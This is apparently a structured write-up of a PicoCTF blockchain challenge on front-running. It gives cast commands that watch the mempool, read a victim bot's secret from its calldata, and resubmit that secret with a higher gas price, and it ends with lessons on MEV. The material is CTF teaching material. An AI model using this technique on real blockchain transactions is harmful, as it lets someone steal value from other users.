# Front Running

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-99282386B8E7C0FD`
> Repository: La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC
> Original path: Blockchain/front_running.md
> Source: https://github.com/La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC/blob/d7983165cb1784b022a2faaf485b62fcc30280e2/Blockchain/front_running.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

A mysterious vault contract releases a flag to whoever provides the correct pre-image of a stored hash. A "Victim Bot" has already discovered the solution and is attempting to submit it, but their transaction uses a very low gas price. Because Ethereum transactions sit in the mempool before being mined, anyone monitoring the mempool can copy the solution and submit their own transaction with a higher gas price, causing it to be mined first. This challenge demonstrates front-running, a real attack pattern in blockchain systems.

## Concept

A mysterious vault contract releases a flag to whoever provides the correct pre-image of a stored hash. A "Victim Bot" has already discovered the solution and is attempting to submit it, but their transaction uses a very low gas price. Because Ethereum transactions sit in the mempool before being mined, anyone monitoring the mempool can copy the solution and submit their own transaction with a higher gas price, causing it to be mined first. This challenge demonstrates front-running, a real attack pattern in blockchain systems.

## Objective

Reproduce the documented solution for Front Running and recover the flag.

## Prerequisites

- cast (Foundry) Ethereum JSON-RPC ABI calldata decoding

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1 — Monitor Pending Transactions
- Step 1 — Monitor Pending Transactions (command 2)
- Step 2 — Inspect the Victim Transaction
- Step 2 — Inspect the Victim Transaction (command 2)

## Phases

### analysis: Step 1 — Monitor Pending Transactions

Create a filter to watch pending transactions: This returns a filter ID, for example: Now poll the mempool: This returns hashes of pending transactions.

```bash
cast rpc eth_newPendingTransactionFilter --rpc-url http://candy-mountain.picoctf.net:54276
```

**Expected:** 0x1

### analysis: Step 1 — Monitor Pending Transactions (command 2)

Create a filter to watch pending transactions: This returns a filter ID, for example: Now poll the mempool: This returns hashes of pending transactions.

```bash
cast rpc eth_getFilterChanges 0x1 --rpc-url http://candy-mountain.picoctf.net:54276
```

**Expected:** 0x1

### analysis: Step 2 — Inspect the Victim Transaction

Retrieve the transaction details: Example output (trimmed): The input field contains ABI-encoded calldata. Decoding the calldata reveals the string argument the victim is submitting: This is the secret preimage required by the vault.

```bash
cast tx  --rpc-url http://candy-mountain.picoctf.net:54276
```

**Expected:** to:    0x5FbDB2315678afecb367f032d93F642f64180aa3
input: 0x76fe1e92...

### analysis: Step 2 — Inspect the Victim Transaction (command 2)

Retrieve the transaction details: Example output (trimmed): The input field contains ABI-encoded calldata. Decoding the calldata reveals the string argument the victim is submitting: This is the secret preimage required by the vault.

Documented artifact:
<REDACTED_FLAG>

**Expected:** to:    0x5FbDB2315678afecb367f032d93F642f64180aa3
input: 0x76fe1e92...

### analysis: Step 3 — Front-Run the Transaction

The victim used a gas price of: Submit the same function call with a higher gas price so miners prioritize your transaction: Because the gas price is higher, miners include the attacker transaction before the victim's.

```bash
cast send 0x5FbDB2315678afecb367f032d93F642f64180aa3 \
"solve(string)" \
"<REDACTED_FLAG>" \
--rpc-url http://candy-mountain.picoctf.net:54276 \
--private-key  \
--gas-price 2000000000 \
--gas-limit 150000
```

**Expected:** 1000000000

### analysis: Result

The vault accepts the solution from the attacker instead of the victim. The dashboard updates to show:

**Expected:** SUCCESS: HEIST COMPLETE!

## Lessons Learned

- Ethereum transactions are public before confirmation.
- Secrets sent directly in transaction calldata can be stolen.
- Miners prioritize transactions based on gas price, enabling front-running.
- This behavior forms the basis of MEV (Maximal Extractable Value) strategies used by bots in real DeFi ecosystems.

## Source

- Repository: `La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC`
- Path: `Blockchain/front_running.md`
- Commit: `d7983165cb1784b022a2faaf485b62fcc30280e2`
- URL: https://github.com/La-Salle-Cyber-Security/PicoCTF-Writeups-2026-LSCSC/blob/d7983165cb1784b022a2faaf485b62fcc30280e2/Blockchain/front_running.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
